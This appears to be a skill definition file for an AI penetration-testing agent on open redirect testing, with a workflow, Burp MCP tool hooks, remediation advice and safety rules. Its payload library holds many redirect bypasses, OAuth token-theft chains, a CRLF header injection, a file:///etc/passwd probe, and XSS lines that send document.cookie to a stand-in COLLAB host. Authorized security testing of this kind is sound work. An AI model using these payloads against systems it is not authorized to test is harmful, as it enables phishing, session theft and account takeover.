---
skill: open-redirect
name: Open Redirect Testing
version: 1.0.0
category: injection
severity: medium
owasp: [A01:2021]
cwe: [CWE-601]
tags: [vapt, redirect, open-redirect, phishing, oauth]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents, url_encode, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, redirect_params, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Open Redirect

## Purpose
Detect open redirect — user-controlled redirect targets in `Location`
header, `meta refresh`, JS `location`, `window.location`, or
`<a href>`. Enables phishing, OAuth token theft, SSRF chains, and
XSS escalation via `javascript:`/`data:` schemes.

## When to Use
- Login flows (`?next=`, `?redirect=`, `?return=`, `?continue=`,
  `?returnUrl=`, `?returnTo=`, `?url=`, `?target=`, `?dest=`,
  `?destination=`, `?redir=`, `?redirurl=`, `?goto=`, `?link=`).
- Logout flows (`?redirect=`).
- SSO / OAuth callback (`?redirect_uri=`, `?callback=`).
- Password reset confirm.
- Email verification links.
- Any "return to previous page" mechanism.
- 404 / error pages reflecting path.

## Preconditions & Signals
- `Location` header reflects a parameter.
- `redirect` / `next` / `return` param present in URL.
- Response body contains `<meta http-equiv="refresh" content="0;url=...">`.
- Response body contains `window.location = '...'` or
  `location.href = '...'` in JS.
- Response body contains `<a href="...">` pointing to user input.
- Error page reflects the requested path in a "click here" link.

## Agent Workflow
1. **Enumerate candidate params** via `get_proxy_history` +
   `get_sitemap`. Look for `redirect`, `next`, `return`, `continue`,
   `url`, `target`, `dest`, `destination`, `redir`, `goto`, `link`,
   `redirect_uri`, `callback`, `return_to`, `returnUrl`, `returnTo`,
   `success`, `fail`, `redirect_to`, `back`, `from`, `fwd`, `forward`.
2. **Baseline** — send `?next=https://target.example/dashboard`
   (in-app path) → capture redirect.
3. **Protocol-relative probe** — `?next=//evil.example` (browser
   resolves as `https://evil.example`).
4. **Full URL probe** — `?next=https://evil.example`.
5. **Bypass techniques**:
   - Prefix match: `?next=https://target.example.evil.example`
   - Suffix match: `?next=https://evil.target.example`
   - `@` trick: `?next=https://target.example@evil.example`
   - Backslash: `?next=https://evil.example\@target.example`
   - Protocol-relative: `?next=//evil.example`
   - Backslash-relative: `?next=\/\/evil.example`
   - Whitespace: `?next=%20https://evil.example`
   - Newline: `?next=%0ahttps://evil.example`
   - Tab: `?next=%09https://evil.example`
   - Null byte: `?next=https://evil.example%00`
   - Encoded: `?next=https%3a%2f%2fevil.example`
   - Double-encoded: `?next=https%253a%252f%252fevil.example`
   - CRLF injection: `?next=https://target.example%0d%0aLocation:%20https://evil.example`
   - Unicode: `?next=https://evil.example／／` (fullwidth slashes)
   - IDN: `?next=https://evіl.example` (Cyrillic і)
6. **Scheme bypass**:
   - `javascript:alert(1)` — XSS via redirect
   - `data:text/html,<script>alert(1)</script>` — XSS
   - `vbscript:msgbox(1)` — IE
   - `blob:...` — same-origin content
   - `filesystem:...`
   - `file:///etc/passwd` — local file read (browser-dependent)
7. **Host bypass** — for absolute URL restrictions:
   - `?next=//target.example@evil.example`
   - `?next=https://target.example:80@evil.example`
   - `?next=https://evil.example#target.example`
   - `?next=https://evil.example?target.example`
   - `?next=https://evil.example/.target.example`
   - `?next=https://[::1]` (IPv6) — if `target.example` allowlist
   - `?next=https://0x7f000001` (hex IP)
   - `?next=https://2130706433` (decimal IP)
8. **Path traversal to bypass**:
   - `?next=/app/../..//evil.example`
   - `?next=/\evil.example`
   - `?next=/\\evil.example`
9. **Confirm** — send request, capture `Location` header with
   attacker-controlled URL, and (for scheme-based) execute in browser.
10. **Chain assessment**:
    - With OAuth: `?redirect_uri=https://evil.example` accepted by
      IdP → token theft.
    - With SSRF: `?url=` accepted by server → internal fetch.
    - With XSS: `?next=javascript:alert(1)` → reflected XSS.
    - With password reset: `?next=//evil.example` → victim clicked
      link → attacker phishing domain.
11. **Evidence** — request, response (`Location` header), PoC URL,
    browser confirmation, chain impact.

## Payload Library

**Basic payloads**
```
?next=https://evil.example
?next=http://evil.example
?next=//evil.example
?next=https://evil.example/
?next=https://evil.example/path
```

**Bypass — prefix/suffix match**
```
?next=https://target.example.evil.example
?next=https://evil.target.example
?next=https://target.example-evil.example
?next=https://target.example%2eevil.example
?next=https://target.example%00.evil.example
?next=https://target.example%09.evil.example
```

**Bypass — @ trick**
```
?next=https://target.example@evil.example
?next=https://target.example:80@evil.example
?next=https://user:pass@evil.example
?next=https://target.example%40evil.example
```

**Bypass — backslash**
```
?next=https://evil.example\@target.example
?next=\/\/evil.example
?next=/\/evil.example
?next=/\evil.example
?next=%5c%5cevil.example
```

**Bypass — protocol-relative**
```
?next=//evil.example
?next=////evil.example
?next=\/\/\/\/evil.example
?next=%2f%2fevil.example
?next=%252f%252fevil.example
```

**Bypass — whitespace / control chars**
```
?next=%20https://evil.example
?next=%09https://evil.example
?next=%0ahttps://evil.example
?next=%0d%0ahttps://evil.example
?next=https://evil.example%0a
?next=https://evil.example%09
```

**Bypass — null byte**
```
?next=https://evil.example%00
?next=https://evil.example%00.html
?next=https://target.example%00.evil.example
```

**Bypass — scheme variations**
```
?next=javascript:alert(1)
?next=JaVaScRiPt:alert(1)
?next=java%0ascript:alert(1)
?next=javascript%3aalert(1)
?next=data:text/html,<script>alert(1)</script>
?next=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
?next=vbscript:msgbox(1)
?next=file:///etc/passwd
?next=blob:https://target.example/uuid
```

**Bypass — encoded**
```
?next=https%3a%2f%2fevil.example
?next=https:%2f%2fevil.example
?next=https%253a%252f%252fevil.example
?next=%68ttps%3a%2f%2fevil.example
?next=https://%65vil.example
?next=%2568ttps%253a%252f%252fevil.example
```

**Bypass — Unicode / homoglyph**
```
?next=https://evil.example／／
?next=https://evil.example：
?next=https://evіl.example        (Cyrillic і)
?next=https://еvil.example        (Cyrillic е)
?next=https://evil.example．      (fullwidth period)
?next=https://evil。example        (ideographic full stop)
```

**Bypass — IPv6 / IP encoding**
```
?next=https://[::1]
?next=https://[::ffff:127.0.0.1]
?next=https://0x7f000001
?next=https://2130706433
?next=https://0177.0.0.1
?next=https://127.1
?next=https://127.0.1
```

**Bypass — path traversal**
```
?next=/app/../..//evil.example
?next=/../../../evil.example
?next=/app/..%2f..%2f..%2fevil.example
```

**Bypass — URL parser confusion**
```
?next=https://evil.example#target.example
?next=https://evil.example?target.example
?next=https://evil.example/.target.example
?next=https://target.example/../../evil.example
?next=https://evil.example\@target.example
?next=https://evil.example%2f@target.example
```

**Bypass — fragment**
```
?next=https://evil.example#@target.example
?next=#https://evil.example
```

**Bypass — multiple `?next`**
```
?next=target.example&next=https://evil.example
?next=https://evil.example&next=target.example
```

**Bypass — array syntax (framework-specific)**
```
?next[]=https://evil.example
?next[0]=https://evil.example
```

**Bypass — scheme + host with credentials**
```
?next=https://target.example@evil.example:80
?next=https://user@target.example@evil.example
?next=https://target.example:8080@evil.example
```

**Bypass — mixed content / downgrade**
```
?next=http://evil.example       (from HTTPS)
?next=https://evil.example:80
?next=https://evil.example:443
```

**Chain — OAuth redirect_uri**
```
?redirect_uri=https://evil.example/cb
?redirect_uri=https://target.example.evil.example/cb
?redirect_uri=https://evil.example?target.example
```
(IdP accepts → token/authorization code sent to evil.example.)

**Chain — OAuth open redirect via IdP**
```
https://idp.example/authorize?client_id=TARGET&redirect_uri=https://target.example/cb&state=x
```
Then:
```
https://target.example/cb?code=CODE&state=x&redirect_uri=https://evil.example
```
(If target `/cb` follows `?redirect_uri=` → code forwarded.)

**Chain — password reset open redirect**
```
?next=//evil.example
```
(Victim resets password → clicks "continue" → phishing page.)

**Chain — SSRF**
```
?url=https://evil.example
```
(If server fetches the URL → SSRF; cross-ref SSRF skill.)

**Chain — CRLF in redirect param**
```
?next=https://target.example%0d%0aLocation:%20https://evil.example
```
(Cross-ref `05-crlf-injection`.)

**Chain — XSS via javascript:**
```
?next=javascript:alert(document.domain)
?next=javascript:fetch('https://COLLAB/?c='+btoa(document.cookie))
```
(If `Location: javascript:...` accepted → XSS in some browsers.)

**Chain — data: XSS**
```
?next=data:text/html,<script>fetch('https://COLLAB/?c='+btoa(document.cookie))</script>
```

**Post-parameter redirect probes**
```
POST /login
next=https://evil.example
redirect=https://evil.example
```

**Header-based redirect**
```
X-Forwarded-Host: evil.example
X-Forwarded-For: evil.example
```
(Cross-ref `04`/`38` host header injection.)

**Redirect in body (meta refresh)**
```html
<meta http-equiv="refresh" content="0;url=https://evil.example">
```
(Test by sending payload that appears in body — not URL.)

**Redirect in body (JS)**
```html
<script>window.location = "https://evil.example";</script>
<script>location.href = "https://evil.example";</script>
<script>location.replace("https://evil.example");</script>
<script>location.assign("https://evil.example");</script>
```

**Redirect in body (link)**
```html
<a href="https://evil.example">Continue</a>
```

**Detection probes (no redirect, but response echoes URL)**
```
?next=https://target.example/path
```
(If response contains the URL in body/href/location but doesn't
redirect — check if used for phishing.)

**Test redirect after form POST**
```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=x&password=x&next=https://evil.example
```

**Test after successful login**
```
POST /login → 302 Location: /dashboard
Modify: ?next=https://evil.example
POST /login → 302 Location: https://evil.example
```

**Test after logout**
```
GET /logout?next=https://evil.example
→ 302 Location: https://evil.example
```

**Test next parameter in OAuth state**
```
?state=https://evil.example
→ state accepted as redirect after callback?
```

**Test Referer-based redirect**
```
Referer: https://evil.example
→ app uses Referer as redirect target
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `Location: https://evil.example` from user input | Open redirect confirmed |
| `Location: //evil.example` | Confirmed |
| `Location: javascript:alert(1)` | XSS-class (high) |
| `Location: data:...` | XSS-class |
| `<meta refresh>` reflects user input | Confirmed (in-body) |
| `<script>location=...</script>` reflects | Confirmed (in-body) |
| `<a href="evil.example">` reflects | Confirmed (link) |
| `Location: /path` (same-origin only) | Not open redirect |
| Location rejected / normalized to `/` | Blocked |

## False Positives
- App redirects to `https://target.example/...` only — same-origin
  redirect is safe.
- App validates allowlist of hosts — safe.
- App uses `Location: /local/path` — safe.
- WAF blocks the URL — retry with encoding.
- Response is 200 with `Location` in body only (not header) — check
  if body is `<meta>` or `<a>` — still open redirect.
- Param is echoed in link but the link target is the app's own
  redirector that validates — check recursively.

## Burp MCP Hooks
- `get_proxy_history` to find redirect params in previous requests.
- `send_http1_request` for each payload; capture `Location` header.
- `set_active_editor_contents` for Repeater.
- `url_encode` for encoding bypasses.
- `send_burp_collaborator` for OOB confirm (redirect to collaborator
  → collaborator receives request, proving the redirect fires).
- `get_burp_collaborator_interactions` to confirm.

## Reporting
Endpoint, param, technique, payload, `Location` header evidence,
chain (OAuth / XSS / SSRF), impact (phishing, token theft, XSS),
CVSS.

## Remediation
- Use `Location: /relative/path` only.
- If absolute URL required, use allowlist of hosts (exact match, no
  regex).
- Resolve relative URL against base; reject if host differs.
- Reject schemes other than `http` / `https` (reject `javascript:`,
  `data:`, `file:`, `vbscript:`).
- Do not accept `//` (protocol-relative) unless intended.
- Do not accept `@` in redirect target.
- Do not accept `\` in redirect target.
- Do not reflect `Host` / `X-Forwarded-Host` into `Location`.
- Use `redirect_uri` allowlist in OAuth (exact match, no wildcards).
- Log redirect targets.
- For OAuth: enforce PKCE + state; validate `redirect_uri` server-side.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Do not use open redirect for phishing real users.
- Do not redirect to attacker-controlled domains for real users
  during testing — use collaborator (test only).
- Do not chain to XSS beyond proof (`alert(document.domain)` or OOB
  canary).
- Stop at proof.
- Log every request.

## References
- OWASP: "Unvalidated Redirects and Forwards"
- CWE-601
- PortSwigger: "Open redirection"
- OWASP: "Open Redirect Cheat Sheet"

## Card

```markdown
---
skill: open-redirect
card: true
full: full/89-open-redirect.md
severity: medium
---
# Open Redirect — Card

## Purpose
User-controlled redirect targets → phishing, OAuth token theft, XSS.

## Load when
- `?redirect=`, `?next=`, `?return=`, `?url=`, `?continue=`,
  `?returnUrl=`, `?goto=`, `?dest=`, `?redirect_uri=`
- Login / logout / password-reset flows
- 404 / error pages

## Signals
- `Location:` header reflects param
- `<meta refresh>` / `window.location` in body reflects param
- Response body has `<a href>` reflecting param
- OAuth `redirect_uri` accepted

## Top payloads
| Goal | Payload |
|---|---|
| Basic | `?next=https://evil.example` |
| Protocol-relative | `?next=//evil.example` |
| Prefix bypass | `?next=https://target.example.evil.example` |
| @ trick | `?next=https://target.example@evil.example` |
| Backslash | `?next=/\evil.example` |
| XSS via scheme | `?next=javascript:alert(1)` |
| data: XSS | `?next=data:text/html,<script>alert(1)</script>` |
| Encoded | `?next=https%3a%2f%2fevil.example` |

## MCP tools
`send_http1_request`, `url_encode`, `set_active_editor_contents`,
`send_burp_collaborator` (OOB confirm).

## Confirmed when
- `Location: <attacker URL>` from user input
- `Location: javascript:...` or `data:...` (XSS class)

## Load full skill for
- Full bypass catalogue
- OAuth redirect_uri chains
- SSRF chains
- IDN / unicode bypasses

## Cross-refs
- CRLF → `05` · Host header → `04`/`38`
- SSRF → separate
- XSS via `javascript:` → `10`
```